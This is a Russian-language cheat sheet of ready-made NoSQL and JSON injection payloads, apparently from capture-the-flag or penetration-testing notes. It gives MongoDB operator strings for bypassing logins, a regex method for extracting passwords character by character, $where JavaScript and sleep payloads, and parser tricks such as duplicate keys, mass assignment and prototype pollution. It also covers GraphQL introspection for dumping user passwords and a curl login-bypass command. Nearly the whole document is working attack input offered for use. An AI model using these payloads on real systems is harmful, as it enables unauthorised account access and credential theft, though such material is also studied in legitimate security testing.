# NoSQL / JSON инъекции — готовые строки

> MongoDB и JSON-API. Признак: запрос уходит как JSON (`Content-Type: application/json`) или бэкенд на Node/Mongo.

## Обход логина — JSON-тело
Было: `{"user":"admin","pass":"x"}` → подставь операторы:
```json
{"user":"admin","pass":{"$ne":null}}
{"user":"admin","pass":{"$ne":"x"}}
{"user":{"$ne":null},"pass":{"$ne":null}}
{"user":{"$gt":""},"pass":{"$gt":""}}
{"user":"admin","pass":{"$regex":"^.*"}}
{"user":{"$in":["admin"]},"pass":{"$ne":"x"}}
```

## Обход логина — в URL/форме (x-www-form-urlencoded)
```
user[$ne]=null&pass[$ne]=null
user=admin&pass[$ne]=x
user[$gt]=&pass[$gt]=
user[$regex]=.*&pass[$regex]=.*
```

## Подбор пароля по символам ($regex)
```json
{"user":"admin","pass":{"$regex":"^f"}}
{"user":"admin","pass":{"$regex":"^f1"}}
{"user":"admin","pass":{"$regex":"^f13"}}
```
Если ответ «успех» — первый символ угадан, наращивай. Автоматизируй на Python (`requests`, цикл по `string.printable`).

## MongoDB операторы-ниндзя
```
$ne  $eq  $gt  $gte  $lt  $lte  $in  $nin  $regex  $exists  $where  $or  $and
```
`$where` — выполнение JS на сервере (если включено):
```json
{"$where":"this.pass.length > 0"}
{"$where":"sleep(5000)"}
```

## JSON-трюки (парсеры)
```
Дублирующий ключ:    {"role":"user","role":"admin"}   (часто берётся последний)
Тип-жонглирование:   {"admin": true}  вместо  "admin":"false"
Массив вместо строки: {"id":["1"]}  или  {"id":{"a":1}}  — ломает проверки
Лишние поля:          добавь {"isAdmin":true,"role":"admin"} — мало кто фильтрует
Юникод-обход:         admin  =  admin
Вложенность/прото:    {"__proto__":{"admin":true}}  (prototype pollution в Node)
```

## GraphQL (если `/graphql`)
```
# интроспекция — вытащить всю схему:
{"query":"{__schema{types{name fields{name}}}}"}
# затем запрашивай подозрительные поля:
{"query":"{users{username password}}"}
{"query":"{flag}"}
```
Инструмент: GraphQL Voyager / встроенный GraphiQL по адресу `/graphql`.

## Быстрый тест curl
```bash
curl -s http://TARGET/api/login -H 'Content-Type: application/json' \
  -d '{"user":"admin","pass":{"$ne":null}}'
```

Справочник: `05_REPOS/PayloadsAllTheThings/NoSQL Injection/` и `.../GraphQL Injection/`
